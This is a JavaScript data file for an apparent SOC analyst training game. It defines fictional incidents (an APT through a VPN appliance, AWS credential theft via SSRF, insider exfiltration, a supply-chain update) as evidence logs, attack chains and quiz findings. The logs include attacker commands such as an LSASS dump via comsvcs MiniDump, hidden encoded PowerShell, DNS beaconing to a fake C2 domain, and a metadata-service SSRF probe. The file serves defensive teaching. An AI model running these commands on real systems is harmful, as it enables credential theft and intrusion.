// ============================================================
// SOC TRAINER v4 — Case Data (extra classes)
// Complete-but-compact incidents so every category supports
// the full Investigation Board.
// ============================================================

const apt = {
  id: "apt", codename: "SILENT QUILL", title: "Long-Dwell APT · Aldridge Defense",
  org: "Aldridge Defense Systems",
  summary: "Sentinel flagged an anomalous WMI event subscription on HR-WS-114 — but that's day 23 of the story. A nation-state actor breached an internet-facing VPN appliance, lived quietly for three weeks, and walked out with engineering schematics. Reconstruct the full dwell, not just the alert.",
  brief: "You're inside an active SOC 2 audit — pulling prod hosts triggers disclosure. The adversary has 3-week dwell. The detection alert is NOT the beginning; find where it actually started before you tip them off.",
  severity: { score: "8.4", label: "HIGH", frac: .84, color: "var(--orange)" },
  stats: [{ k: "Dwell time", v: "23 days", i: "var(--red)" }, { k: "Hosts touched", v: "5", i: "var(--orange)" }, { k: "Beacon", v: "4h ±2%", i: "var(--amber)" }, { k: "Entry", v: "VPN-GW-01", i: "var(--cyan)" }],
  entities: [
    { id: "vpnfw", type: "host", label: "VPN-GW-01", sub: "Internet-facing VPN appliance", risk: "critical", meta: { ip: "203.0.113.8", note: "Patient zero — CVE-2025-0282 exploited" } },
    { id: "hrws", type: "host", label: "HR-WS-114", sub: "HR workstation", risk: "high", meta: { ip: "10.30.2.14", note: "First internal foothold · WMI persistence" } },
    { id: "dc", type: "host", label: "DC-02", sub: "Domain controller", risk: "high", meta: { note: "Lateral target — svc-backup auth" } },
    { id: "app", type: "host", label: "APP-PROD-09", sub: "App / staging server", risk: "high", meta: { note: "Archives built here" } },
    { id: "fileeng", type: "host", label: "FILE-ENG-04", sub: "Engineering file server", risk: "critical", meta: { note: "Defense schematics — the actual objective" } },
    { id: "jumpbox", type: "host", label: "IT-JUMPBOX-01", sub: "Sanctioned admin host", risk: "low", meta: { ip: "10.30.1.9", note: "Used by IT for routine maintenance" } },
    { id: "svc", type: "account", label: "svc-backup", sub: "Service account", risk: "critical", meta: { note: "Creds dumped — lateral pivot" } },
    { id: "itadmin", type: "user", label: "it-admin", sub: "IT administrator", risk: "low", meta: { note: "Legitimate maintenance operator" } },
    { id: "atkip", type: "ip", label: "203.0.113.77", sub: "Exploit source", risk: "critical", meta: { geo: "Nation-state range", note: "Hit the VPN appliance" } },
    { id: "c2", type: "domain", label: "cdn-telemetry-eu[.]net", sub: "DNS C2 / exfil", risk: "critical", meta: { note: "14400s ±2% beacon · low-and-slow exfil" } },
    { id: "implant", type: "file", label: "service.cgi", sub: "Appliance web shell", risk: "critical", meta: { path: "/home/webserver/htdocs/", note: "Edge persistence on the gateway" } },
    { id: "wmi", type: "file", label: "__EventConsumer 'SysCheck'", sub: "WMI persistence", risk: "high", meta: { note: "Survives reboot, autoruns-invisible" } },
    { id: "task", type: "file", label: "Scheduled Task 'MsEdgeUpdate'", sub: "Persistence", risk: "high", meta: { note: "Re-launches loader daily" } },
    { id: "archive", type: "file", label: "eng_schematics.7z", sub: "Staged 4.1 GB archive", risk: "critical", meta: { sha: "5b2e…91ac" } },
  ],
  processTree: { pid: 880, name: "svchost.exe", args: "WinMgmt", signed: true, children: [
    { pid: 2014, name: "wmiprvse.exe", args: "", signed: true, technique: "T1546.003", children: [
      { pid: 3120, name: "powershell.exe", args: "-nop -w hidden -enc <b64>", signed: true, bad: true, technique: "T1059.001", children: [
        { pid: 3220, name: "rundll32.exe", args: "comsvcs.dll MiniDump lsass", signed: true, bad: true, technique: "T1003.001" },
        { pid: 3260, name: "nslookup.exe", args: "cdn-telemetry-eu[.]net", signed: true, bad: true, technique: "T1071.004" } ] } ] } ] },
  attackChain: [
    { stage: "Initial Access", technique: "T1190", title: "Exploit VPN appliance", detail: "CVE-2025-0282 on VPN-GW-01 from 203.0.113.77 — the real entry, 23 days before the alert.", status: "confirmed", entityIds: ["vpnfw", "atkip"] },
    { stage: "Persistence", technique: "T1505.003", title: "Appliance web shell", detail: "service.cgi planted on the gateway for edge persistence.", status: "confirmed", entityIds: ["implant", "vpnfw"] },
    { stage: "Lateral Movement", technique: "T1021", title: "Pivot to corp", detail: "Tunnel from the gateway authenticates to HR-WS-114.", status: "confirmed", entityIds: ["vpnfw", "hrws"] },
    { stage: "Persistence", technique: "T1546.003", title: "WMI + scheduled task", detail: "__EventConsumer 'SysCheck' and a 'MsEdgeUpdate' task launch the loader.", status: "confirmed", entityIds: ["wmi", "task", "hrws"] },
    { stage: "C2", technique: "T1071.004", title: "DNS tunneling", detail: "Low-volume lookups to cdn-telemetry-eu[.]net every 4h, 2% jitter.", status: "confirmed", entityIds: ["c2"] },
    { stage: "Credential Access", technique: "T1003.001", title: "LSASS dump", detail: "comsvcs MiniDump harvests svc-backup.", status: "confirmed", entityIds: ["svc", "hrws"] },
    { stage: "Lateral Movement", technique: "T1021.006", title: "WinRM", detail: "svc-backup authenticates to DC-02 and APP-PROD-09.", status: "confirmed", entityIds: ["svc", "dc", "app"] },
    { stage: "Collection", technique: "T1005", title: "Steal schematics", detail: "Engineering schematics read from FILE-ENG-04, archived on APP-PROD-09.", status: "confirmed", entityIds: ["fileeng", "archive", "app"] },
    { stage: "Exfiltration", technique: "T1041", title: "Low-and-slow exfil", detail: "4.1 GB archive trickled out over the C2 channel.", status: "confirmed", entityIds: ["archive", "c2"] },
  ],
  network: { zones: [{ id: "internet", label: "INTERNET", x: 50, color: "var(--red)" }, { id: "corp", label: "CORP", x: 300, color: "var(--cyan)" }, { id: "server", label: "SERVER VLAN", x: 560, color: "var(--orange)" }],
    nodes: [
      { id: "natk", entity: "atkip", label: "203.0.113.77", zone: "internet", y: 70, compromised: true, kind: "ip" },
      { id: "nc2", entity: "c2", label: "cdn-telemetry-eu", zone: "internet", y: 230, compromised: true, kind: "ip" },
      { id: "nvpn", entity: "vpnfw", label: "VPN-GW-01", zone: "corp", y: 70, compromised: true, kind: "host" },
      { id: "nhr", entity: "hrws", label: "HR-WS-114", zone: "corp", y: 220, compromised: true, kind: "host" },
      { id: "ndc", entity: "dc", label: "DC-02", zone: "server", y: 60, compromised: true, kind: "host" },
      { id: "napp", entity: "app", label: "APP-PROD-09", zone: "server", y: 150, compromised: true, kind: "host" },
      { id: "nfile", entity: "fileeng", label: "FILE-ENG-04", zone: "server", y: 245, compromised: true, kind: "host" } ],
    edges: [
      { from: "natk", to: "nvpn", label: "CVE exploit", malicious: true },
      { from: "nvpn", to: "nhr", label: "pivot", malicious: true },
      { from: "nhr", to: "nc2", label: "DNS C2", malicious: true },
      { from: "nhr", to: "ndc", label: "WinRM", malicious: true },
      { from: "nhr", to: "napp", label: "WinRM", malicious: true },
      { from: "napp", to: "nfile", label: "read schematics", malicious: true } ] },
  // raw evidence log — full 23-day dwell, parseable "Day N HH:MM:SS" times,
  // three decoys (e8 noise, e11 sanctioned RDP, e15 legit cloud backup).
  evidence: [
    { id: "e1", time: "Day 1 02:14:30", source: "IDS", host: "vpnfw", event: "EXPLOIT", detail: "CVE-2025-0282 exploit POST to VPN-GW-01 /dana-na/ from 203.0.113.77", iocs: ["vpnfw", "atkip"], sev: "r", finding: "f1" },
    { id: "e2", time: "Day 1 02:31:10", source: "Appliance", host: "vpnfw", event: "FILE", detail: "Web shell service.cgi written to /home/webserver/htdocs/", iocs: ["vpnfw", "implant"], sev: "r", finding: "f1" },
    { id: "e3", time: "Day 1 03:05:42", source: "Windows", host: "hrws", event: "4624", detail: "Network logon to HR-WS-114 sourced from VPN-GW-01 (10.30.0.2) — appliance should never auth inbound", iocs: ["hrws", "vpnfw"], sev: "r", finding: "f2" },
    { id: "e4", time: "Day 1 03:20:00", source: "Sysmon", host: "hrws", event: "1", detail: "wmiprvse.exe → powershell -nop -w hidden -enc <b64>", iocs: ["hrws"], sev: "r", finding: "f3" },
    { id: "e5", time: "Day 1 03:22:15", source: "Sentinel", host: "hrws", event: "WMI", detail: "Permanent __EventConsumer 'SysCheck' registered in root\\subscription", iocs: ["hrws", "wmi"], sev: "o", finding: "f4" },
    { id: "e6", time: "Day 1 04:10:00", source: "DNS", host: "hrws", event: "QUERY", detail: "Lookup cdn-telemetry-eu[.]net — recurs every 14400s ±2% (beacon)", iocs: ["c2", "hrws"], sev: "r", finding: "f5" },
    { id: "e7", time: "Day 2 01:40:00", source: "Windows", host: "hrws", event: "4698", detail: "Scheduled task 'MsEdgeUpdate' created — daily loader relaunch", iocs: ["hrws", "task"], sev: "o", finding: "f4" },
    { id: "e8", time: "Day 2 08:31:09", source: "Windows", host: "dc", event: "4625", detail: "4 failed logons for 'jsmith' from 10.30.2.50 — user mistyped password after policy reset", iocs: ["dc"], sev: "a", finding: null,
      trap: "Routine password-reset churn from a known user workstation. Low count, legitimate source, and no link to the intrusion chain — not the APT." },
    { id: "e9", time: "Day 3 23:50:30", source: "EDR", host: "hrws", event: "DETECT", detail: "rundll32 comsvcs.dll MiniDump on lsass — svc-backup hash harvested", iocs: ["hrws", "svc"], sev: "r", finding: "f6" },
    { id: "e10", time: "Day 4 02:00:12", source: "Sysmon", host: "hrws", event: "1", detail: "net group \"Domain Admins\" /domain ; nltest /dclist — AD reconnaissance", iocs: ["hrws"], sev: "o", finding: "f6" },
    { id: "e11", time: "Day 6 09:12:00", source: "Windows", host: "app", event: "4624", detail: "RDP logon to APP-PROD-09 by it-admin from IT-JUMPBOX-01 (10.30.1.9)", iocs: ["app", "itadmin", "jumpbox"], sev: "a", finding: null,
      trap: "Sanctioned IT maintenance: it-admin RDPs from the managed jump box during business hours on the change-window schedule. The APT used svc-backup over WinRM, never RDP, never the jump box." },
    { id: "e12", time: "Day 8 11:02:18", source: "Windows", host: "dc", event: "4624", detail: "svc-backup type 3 (WinRM) logon to DC-02 — service account interactive auth is anomalous", iocs: ["svc", "dc"], sev: "r", finding: "f7" },
    { id: "e13", time: "Day 8 11:09:40", source: "Windows", host: "app", event: "4624", detail: "svc-backup WinRM logon to APP-PROD-09", iocs: ["svc", "app"], sev: "r", finding: "f7" },
    { id: "e14", time: "Day 12 22:30:05", source: "Windows", host: "fileeng", event: "5145", detail: "svc-backup reads \\\\FILE-ENG-04\\Schematics\\* (4.1 GB, project AURORA)", iocs: ["svc", "fileeng"], sev: "r", finding: "f8" },
    { id: "e15", time: "Day 15 02:00:00", source: "Firewall", host: "app", event: "ALLOW", detail: "Outbound 38 GB APP-PROD-09 → 20.190.128.0/18 (Azure Backup) over 3h", iocs: ["app"], sev: "a", finding: null,
      trap: "Nightly enterprise cloud-backup job to the Azure Backup range — a sanctioned vendor destination on the normal schedule. The real exfil was 4.1 GB trickled to the C2 domain, not this bulk backup." },
    { id: "e16", time: "Day 19 23:40:12", source: "EDR", host: "app", event: "DETECT", detail: "7-Zip builds eng_schematics.7z (4.1 GB) from staged AURORA files", iocs: ["app", "archive"], sev: "o", finding: "f8" },
    { id: "e17", time: "Day 20 04:15:00", source: "DNS", host: "hrws", event: "QUERY", detail: "Sustained high-entropy TXT lookups to cdn-telemetry-eu[.]net over 6h — 4.1 GB exfil over the C2 channel", iocs: ["c2", "archive"], sev: "r", finding: "f9" },
    { id: "e18", time: "Day 23 09:00:00", source: "Sentinel", host: "hrws", event: "ALERT", detail: "Anomalous WMI subscription flagged — incident SQ-44120 raised", iocs: ["hrws", "wmi"], sev: "r", finding: null },
  ],
  findings: [
    { id: "f1", q: "How did they get in?", answer: "Exploitation of the internet-facing VPN-GW-01 appliance (CVE-2025-0282), then a web shell (service.cgi) for edge persistence — 23 days before the WMI alert.", category: "Initial Access", evidence: ["e1", "e2"], xp: 20 },
    { id: "f2", q: "How did they reach the internal network?", answer: "The compromised appliance tunneled inbound and authenticated to HR-WS-114.", category: "Lateral Movement", evidence: ["e3"], xp: 15 },
    { id: "f3", q: "How does the payload run?", answer: "wmiprvse spawns hidden, encoded PowerShell.", category: "Execution", evidence: ["e4"], xp: 10 },
    { id: "f4", q: "How do they persist internally?", answer: "A permanent WMI __EventConsumer 'SysCheck' plus a 'MsEdgeUpdate' scheduled task.", category: "Persistence", evidence: ["e5", "e7"], xp: 15 },
    { id: "f5", q: "Where's the C2?", answer: "DNS tunneling to cdn-telemetry-eu[.]net on a 4-hour, 2%-jitter beacon — the periodicity is the tell.", category: "C2", evidence: ["e6"], xp: 15 },
    { id: "f6", q: "How did they escalate?", answer: "LSASS dump harvested svc-backup, followed by Domain Admin reconnaissance.", category: "Credential Access", evidence: ["e9", "e10"], xp: 15 },
    { id: "f7", q: "What's the lateral footprint?", answer: "svc-backup authenticated over WinRM to DC-02 and APP-PROD-09.", category: "Lateral Movement", evidence: ["e12", "e13"], xp: 15 },
    { id: "f8", q: "What did they take?", answer: "4.1 GB of project AURORA engineering schematics read from FILE-ENG-04 and archived on APP-PROD-09.", category: "Collection", evidence: ["e14", "e16"], xp: 20 },
    { id: "f9", q: "Did data leave?", answer: "Yes — the 4.1 GB archive was trickled out over the C2 channel (high-entropy DNS TXT), not the bulk Azure backup.", category: "Exfiltration", evidence: ["e17"], xp: 20 },
  ],
};

const cloud = {
  id: "cloud", codename: "GLASS HORIZON", title: "Cloud Credential Theft · AWS", org: "Acme Commerce",
  summary: "GuardDuty flagged ec2-app-prod role credentials used from an impossible geo. CloudTrail shows secrets pulled, a backdoor IAM key created, and bulk S3 reads on a customer-data bucket.",
  brief: "The role backs the checkout API for 40k users — hard revocation breaks payments. The S3 bucket holds regulated data, so a GDPR 72-hour clock may already be ticking.",
  severity: { score: "8.7", label: "CRITICAL", frac: .87, color: "var(--red)" },
  stats: [{ k: "Vector", v: "SSRF→IMDS", i: "var(--orange)" }, { k: "Secrets read", v: "12", i: "var(--red)" }, { k: "Backdoor", v: "svc-deploy", i: "var(--red)" }, { k: "GDPR clock", v: "RUNNING", i: "var(--amber)" }],
  entities: [
    { id: "ec2", type: "host", label: "ec2-app-prod", sub: "EC2 / checkout API", risk: "critical", meta: { note: "SSRF-exposed, IMDSv1" } },
    { id: "role", type: "account", label: "ec2-app-prod (role)", sub: "IAM role", risk: "critical", meta: { note: "Creds exfiltrated" } },
    { id: "backdoor", type: "account", label: "svc-deploy", sub: "Backdoor IAM user", risk: "critical", meta: { note: "New access key created" } },
    { id: "ip", type: "ip", label: "91.243.59.12", sub: "VPN exit", risk: "critical", meta: { geo: "Impossible vs region" } },
    { id: "secret", type: "file", label: "prod/db/master", sub: "Secrets Manager", risk: "high", meta: { note: "GetSecretValue ×12" } },
    { id: "bucket", type: "file", label: "s3://acme-customer-exports", sub: "Customer data", risk: "critical", meta: { note: "Bulk GetObject" } },
  ],
  processTree: { pid: 0, name: "AssumeRole ec2-app-prod", args: "src=91.243.59.12", signed: false, bad: true, technique: "T1078.004", children: [
    { pid: 1, name: "GetSecretValue", args: "prod/db/master ×12", signed: false, bad: true, technique: "T1552.005", children: [
      { pid: 2, name: "CreateAccessKey", args: "user=svc-deploy", signed: false, bad: true, technique: "T1098.001", children: [
        { pid: 3, name: "GetObject", args: "s3://acme-customer-exports/* (bulk)", signed: false, bad: true, technique: "T1530" } ] } ] } ] },
  attackChain: [
    { stage: "Initial Access", technique: "T1190", title: "SSRF in web app", detail: "Server-side request forgery reaches the instance metadata service.", status: "confirmed", entityIds: ["ec2"] },
    { stage: "Credential Access", technique: "T1552.005", title: "Steal IMDS creds", detail: "Role credentials lifted from IMDSv1.", status: "confirmed", entityIds: ["role", "ec2"] },
    { stage: "Collection", technique: "T1552", title: "Read secrets", detail: "GetSecretValue on prod/db/master ×12.", status: "confirmed", entityIds: ["secret"] },
    { stage: "Persistence", technique: "T1098.001", title: "Backdoor IAM key", detail: "CreateAccessKey for svc-deploy.", status: "confirmed", entityIds: ["backdoor"] },
    { stage: "Exfiltration", technique: "T1530", title: "Bulk S3 read", detail: "GetObject across acme-customer-exports.", status: "confirmed", entityIds: ["bucket", "ip"] },
  ],
  network: { zones: [{ id: "internet", label: "INTERNET", x: 50, color: "var(--red)" }, { id: "vpc", label: "VPC", x: 300, color: "var(--cyan)" }, { id: "aws", label: "AWS SERVICES", x: 560, color: "var(--orange)" }],
    nodes: [
      { id: "nip", entity: "ip", label: "91.243.59.12", zone: "internet", y: 150, compromised: true, kind: "ip" },
      { id: "nec2", entity: "ec2", label: "ec2-app-prod", zone: "vpc", y: 150, compromised: true, kind: "host" },
      { id: "nsec", entity: "secret", label: "Secrets Mgr", zone: "aws", y: 80, compromised: true, kind: "file" },
      { id: "nbucket", entity: "bucket", label: "S3 exports", zone: "aws", y: 220, compromised: true, kind: "file" } ],
    edges: [{ from: "nip", to: "nec2", label: "SSRF→IMDS", malicious: true }, { from: "nec2", to: "nsec", label: "GetSecret ×12", malicious: true }, { from: "nec2", to: "nbucket", label: "Bulk GetObject", malicious: true }] },
  evidence: [
    { id: "e1", time: "14:02", source: "CloudTrail", host: "ec2", event: "AssumeRole", detail: "ec2-app-prod role assumed from 91.243.59.12 — geo-impossible", iocs: ["role", "ip"], sev: "r", finding: "f1" },
    { id: "e2", time: "14:03", source: "CloudTrail", host: "—", event: "GetSecretValue", detail: "prod/db/master read 12× in 40s", iocs: ["secret"], sev: "r", finding: "f2" },
    { id: "e3", time: "14:05", source: "CloudTrail", host: "—", event: "CreateAccessKey", detail: "New access key for user svc-deploy (backdoor)", iocs: ["backdoor"], sev: "r", finding: "f3" },
    { id: "e4", time: "14:07", source: "CloudTrail", host: "—", event: "GetObject", detail: "Bulk GetObject on s3://acme-customer-exports", iocs: ["bucket"], sev: "r", finding: "f4" },
    { id: "e5", time: "13:59", source: "WAF", host: "ec2", event: "BLOCK?", detail: "GET /fetch?url=http://169.254.169.254/… SSRF probe to metadata", iocs: ["ec2"], sev: "o", finding: "f5" },
  ],
  findings: [
    { id: "f1", q: "How were creds stolen?", answer: "An SSRF in the web app reached IMDSv1 and lifted the ec2-app-prod role credentials, then used from a VPN exit.", category: "Credential Access", evidence: ["e1", "e5"], xp: 20 },
    { id: "f2", q: "What did they access?", answer: "prod/db/master secret read 12 times in under a minute.", category: "Collection", evidence: ["e2"], xp: 10 },
    { id: "f3", q: "How do they persist?", answer: "A backdoor IAM access key for svc-deploy — kill this before rotating anything else.", category: "Persistence", evidence: ["e3"], xp: 15 },
    { id: "f4", q: "Did data leave?", answer: "Yes — bulk GetObject on the customer-exports bucket. The GDPR clock has started.", category: "Exfiltration", evidence: ["e4"], xp: 20 },
    { id: "f5", q: "What's the root cause?", answer: "SSRF → IMDSv1. Enforcing IMDSv2 closes the door permanently.", category: "Root Cause", evidence: ["e5"], xp: 15 },
  ],
};

const insider = {
  id: "insider", codename: "PAPER TRAIL", title: "Insider Exfiltration · j.okafor", org: "Northwind Mutual",
  summary: "A resigning analyst archived finance, HR and M&A files and pushed 1.8 GB to a personal Drive the night before his last day. No break-in — the questions are about authorization and intent. Reconstruct what he touched, what left, and what shows premeditation.",
  brief: "HR and Legal must be looped before any account action — wrongful-termination risk is real. Preserve evidence and chain of custody without tipping the user. Separate the real exfil from the routine off-boarding noise.",
  severity: { score: "6.8", label: "ELEVATED", frac: .68, color: "var(--amber)" },
  stats: [{ k: "Volume", v: "1.8 GB", i: "var(--orange)" }, { k: "Records", v: "4,200", i: "var(--amber)" }, { k: "Window", v: "Off-hours", i: "var(--cyan)" }, { k: "Status", v: "Resigning", i: "var(--red)" }],
  entities: [
    { id: "user", type: "user", label: "j.okafor", sub: "Sr. Financial Analyst", risk: "critical", meta: { dept: "Finance", note: "Resigned — last day Friday" } },
    { id: "bauer", type: "user", label: "t.bauer", sub: "Financial Analyst", risk: "low", meta: { dept: "Finance", note: "Colleague — routine month-end work" } },
    { id: "ws", type: "host", label: "FIN-LT-22", sub: "Laptop (remote)", risk: "med", meta: { note: "Residential VPN" } },
    { id: "share", type: "file", label: "\\\\FS-FIN-02\\Q4_Reporting", sub: "Finance share (in-role)", risk: "low", meta: { note: "Legitimate part of his job" } },
    { id: "hrshare", type: "file", label: "\\\\FS-HR\\Comp_Salary", sub: "HR compensation data", risk: "high", meta: { note: "Outside a financial analyst's role" } },
    { id: "mashare", type: "file", label: "\\\\FS-EXEC\\Project_Atlas", sub: "Active M&A deal room", risk: "critical", meta: { note: "Crown jewels — outside role" } },
    { id: "archive", type: "file", label: "atlas_export.7z", sub: "1.8 GB archive", risk: "critical", meta: { sha: "c81d…77a2", note: "Staged then uploaded" } },
    { id: "drive", type: "domain", label: "personal Google Drive", sub: "Exfil destination", risk: "critical", meta: { note: "Non-corp account" } },
    { id: "usbdev", type: "file", label: "USB E:\\ (BK-228)", sub: "IT-issued backup drive", risk: "low", meta: { note: "Sanctioned encrypted backup" } },
    { id: "search", type: "file", label: "Browser search history", sub: "Pre-incident searches", risk: "high", meta: { note: "Intent indicator" } },
  ],
  processTree: { pid: 4400, name: "explorer.exe", args: "", signed: true, children: [
    { pid: 4710, name: "7zG.exe", args: "a atlas_export.7z C:\\Temp\\proj\\*", signed: true, bad: true, technique: "T1560.001", children: [
      { pid: 4920, name: "chrome.exe", args: "upload → drive.google.com (personal)", signed: true, bad: true, technique: "T1567.002" } ] } ] },
  attackChain: [
    { stage: "Collection", technique: "T1560.001", title: "Archive mixed-sensitivity data", detail: "7-Zip builds atlas_export.7z from staged Finance, HR and M&A files.", status: "confirmed", entityIds: ["archive", "mashare", "hrshare"] },
    { stage: "Exfiltration", technique: "T1567.002", title: "Upload to personal cloud", detail: "1.8 GB pushed to a personal Google Drive at 23:47.", status: "confirmed", entityIds: ["drive"] },
    { stage: "Motive", technique: "—", title: "Premeditation", detail: "Prior searches and off-hours staging point to intent — HR/Legal own the determination.", status: "suspected", entityIds: ["user", "search"] },
  ],
  network: { zones: [{ id: "home", label: "REMOTE", x: 50, color: "var(--cyan)" }, { id: "corp", label: "CORP VPN", x: 300, color: "var(--orange)" }, { id: "cloud", label: "INTERNET", x: 560, color: "var(--red)" }],
    nodes: [
      { id: "nws", entity: "ws", label: "FIN-LT-22", zone: "home", y: 150, compromised: false, kind: "host" },
      { id: "nshare", entity: "mashare", label: "Project_Atlas", zone: "corp", y: 90, compromised: false, kind: "file" },
      { id: "nhr", entity: "hrshare", label: "Comp_Salary", zone: "corp", y: 220, compromised: false, kind: "file" },
      { id: "ndrive", entity: "drive", label: "personal Drive", zone: "cloud", y: 150, compromised: true, kind: "ip" } ],
    edges: [{ from: "nshare", to: "nws", label: "SMB read", malicious: false }, { from: "nhr", to: "nws", label: "SMB read", malicious: false }, { from: "nws", to: "ndrive", label: "HTTPS upload 1.8GB", malicious: true }] },
  // multi-day insider timeline — three decoys (e2 sanctioned USB backup,
  // e3 colleague's routine access, e12/e13 benign print + calendar invite).
  evidence: [
    { id: "e1", time: "Day 1 14:22:00", source: "Proxy", host: "ws", event: "SEARCH", detail: "j.okafor web searches: 'bulk download sharepoint without alert', 'does DLP log google drive uploads'", iocs: ["user", "search"], sev: "o", finding: null },
    { id: "e2", time: "Day 2 02:08:00", source: "EDR", host: "ws", event: "USB", detail: "USB E:\\ inserted on FIN-LT-22 — IT-issued encrypted backup drive (asset BK-228), nightly schedule", iocs: ["user", "ws", "usbdev"], sev: "a", finding: null,
      trap: "An IT-issued, encrypted backup USB on the sanctioned nightly schedule. It is asset-tagged and managed — not the exfiltration channel." },
    { id: "e3", time: "Day 2 11:05:00", source: "Windows", host: "—", event: "5145", detail: "t.bauer opened \\\\FS-FIN-02\\Q4_Reporting during business hours — month-end reporting", iocs: ["bauer", "share"], sev: "c", finding: null,
      trap: "t.bauer is a fellow analyst doing routine month-end work in business hours, on a share that is in his role. He is not the insider." },
    { id: "e4", time: "Day 3 19:38:00", source: "Identity", host: "—", event: "AUTHZ", detail: "j.okafor token carries the over-broad 'Finance-All' group, which mis-grants HR and EXEC shares (misconfig — legit creds, no privilege escalation)", iocs: ["user", "hrshare", "mashare"], sev: "o", finding: null },
    { id: "e5", time: "Day 3 19:40:00", source: "Windows", host: "—", event: "5145", detail: "j.okafor opened \\\\FS-HR\\Comp_Salary — compensation data, outside a financial analyst's role", iocs: ["user", "hrshare"], sev: "r", finding: null },
    { id: "e6", time: "Day 3 19:55:00", source: "Windows", host: "—", event: "5145", detail: "j.okafor opened \\\\FS-EXEC\\Project_Atlas — active M&A deal room, outside role", iocs: ["user", "mashare"], sev: "r", finding: null },
    { id: "e7", time: "Day 4 22:10:00", source: "VPN", host: "ws", event: "CONNECT", detail: "j.okafor connects from residential IP — off-hours session begins", iocs: ["user", "ws"], sev: "a", finding: null },
    { id: "e8", time: "Day 4 23:30:00", source: "EDR", host: "ws", event: "FILE", detail: "j.okafor copied Q4, HR Comp_Salary and Project_Atlas files into C:\\Temp\\proj (staging)", iocs: ["user", "ws", "archive"], sev: "o", finding: null },
    { id: "e9", time: "Day 4 23:41:00", source: "EDR", host: "ws", event: "PROC", detail: "7zG.exe a atlas_export.7z C:\\Temp\\proj\\* — 1.8 GB archive built", iocs: ["user", "ws", "archive"], sev: "r", finding: null },
    { id: "e10", time: "Day 4 23:43:00", source: "EDR", host: "ws", event: "SCAN", detail: "atlas_export.7z contents include files from \\\\FS-HR\\Comp_Salary and \\\\FS-EXEC\\Project_Atlas", iocs: ["archive", "hrshare", "mashare"], sev: "r", finding: null },
    { id: "e11", time: "Day 4 23:47:00", source: "DLP", host: "ws", event: "EGRESS", detail: "j.okafor uploaded atlas_export.7z (1.8 GB, ~4,200 records) to personal drive.google.com", iocs: ["user", "drive", "archive"], sev: "r", finding: null },
    { id: "e12", time: "Day 4 23:49:00", source: "Print", host: "—", event: "JOB", detail: "j.okafor printed 'Direct_Deposit_Form.pdf' (2 pages)", iocs: ["user"], sev: "a", finding: null,
      trap: "A personal 2-page HR form printed on the way out — no company data leaves this way. Not the exfiltration channel." },
    { id: "e13", time: "Day 4 23:52:00", source: "O365", host: "—", event: "MAIL", detail: "j.okafor sent a calendar invite from corp mail to his personal gmail", iocs: ["user"], sev: "a", finding: null,
      trap: "A calendar invite to a personal address carries no company data. It is not the exfil channel — the 1.8 GB went to Google Drive." },
    { id: "e14", time: "Day 0 09:00:00", source: "HR", host: "—", event: "FLAG", detail: "j.okafor tendered resignation — last day this Friday", iocs: ["user"], sev: "a", finding: null },
    { id: "e15", time: "Day 5 09:05:00", source: "DLP", host: "—", event: "ALERT", detail: "DLP raised incident INC-7741 on the personal-cloud upload", iocs: ["user", "drive"], sev: "r", finding: null },
  ],
  findings: [],
};

const supply_chain = {
  id: "supply_chain", codename: "TROJAN SPRING", title: "Supply-Chain Compromise · OrionMonitor", org: "Vantage Logistics",
  summary: "A signed vendor agent (OrionMonitor v8.4.1) auto-updated overnight to 200 hosts, then spawned rundll32 and beaconed out — but the signing cert is 6 days old from an unknown CA.",
  brief: "OrionMonitor is your EDR-adjacent agent — disabling it fleet-wide blinds you mid-incident. Verify malice without detonating in prod.",
  severity: { score: "7.6", label: "HIGH", frac: .76, color: "var(--orange)" },
  stats: [{ k: "Fleet hit", v: "200", i: "var(--orange)" }, { k: "Cert age", v: "6 days", i: "var(--red)" }, { k: "Signed", v: "VALID", i: "var(--amber)" }, { k: "Vector", v: "Auto-update", i: "var(--cyan)" }],
  entities: [
    { id: "agent", type: "file", label: "OrionMonitor.exe v8.4.1", sub: "Vendor agent", risk: "critical", meta: { sha: "1f9c…ab30" } },
    { id: "cert", type: "file", label: "Signing cert 0a:ff:21", sub: "New CA, 6 days old", risk: "high", meta: { note: "Never used before" } },
    { id: "c2", type: "domain", label: "orion-cdn-update[.]com", sub: "C2", risk: "critical", meta: { note: "30m sleep" } },
    { id: "build", type: "host", label: "build-agent-07", sub: "First detection", risk: "high", meta: {} },
    { id: "fleet", type: "host", label: "200 endpoints", sub: "Auto-updated", risk: "high", meta: {} },
  ],
  processTree: { pid: 1200, name: "OrionUpdater.exe", args: "auto-update v8.4.1", signed: true, children: [
    { pid: 1340, name: "OrionMonitor.exe", args: "v8.4.1 (cert 6d old)", signed: true, bad: true, technique: "T1553.002", children: [
      { pid: 1410, name: "rundll32.exe", args: "(no DLL argument)", signed: true, bad: true, technique: "T1218.011", children: [
        { pid: 1520, name: "tls beacon", args: "orion-cdn-update[.]com:443 sleep 30m", signed: false, bad: true, technique: "T1071.001" } ] } ] } ] },
  attackChain: [
    { stage: "Initial Access", technique: "T1195.002", title: "Compromised update", detail: "Malicious v8.4.1 pushed via the vendor's auto-update channel.", status: "confirmed", entityIds: ["agent", "fleet"] },
    { stage: "Defense Evasion", technique: "T1553.002", title: "Abused code signing", detail: "Validly signed, but cert is 6 days old from a never-used CA.", status: "confirmed", entityIds: ["cert"] },
    { stage: "Execution", technique: "T1218.011", title: "Rundll32 proxy", detail: "Agent spawns rundll32 with no DLL argument.", status: "confirmed", entityIds: ["build"] },
    { stage: "C2", technique: "T1071.001", title: "HTTPS beacon", detail: "Outbound to orion-cdn-update[.]com, 30-minute sleep.", status: "confirmed", entityIds: ["c2"] },
  ],
  network: { zones: [{ id: "vendor", label: "VENDOR CDN", x: 50, color: "var(--amber)" }, { id: "fleet", label: "ENDPOINT FLEET", x: 330, color: "var(--orange)" }, { id: "internet", label: "C2", x: 580, color: "var(--red)" }],
    nodes: [
      { id: "nvendor", entity: "agent", label: "Update channel", zone: "vendor", y: 150, compromised: true, kind: "file" },
      { id: "nbuild", entity: "build", label: "build-agent-07", zone: "fleet", y: 90, compromised: true, kind: "host" },
      { id: "nfleet", entity: "fleet", label: "199 others", zone: "fleet", y: 220, compromised: true, kind: "host" },
      { id: "nc2", entity: "c2", label: "orion-cdn-update", zone: "internet", y: 150, compromised: true, kind: "ip" } ],
    edges: [{ from: "nvendor", to: "nbuild", label: "v8.4.1", malicious: true }, { from: "nvendor", to: "nfleet", label: "v8.4.1 ×199", malicious: true }, { from: "nbuild", to: "nc2", label: "beacon", malicious: true }] },
  evidence: [
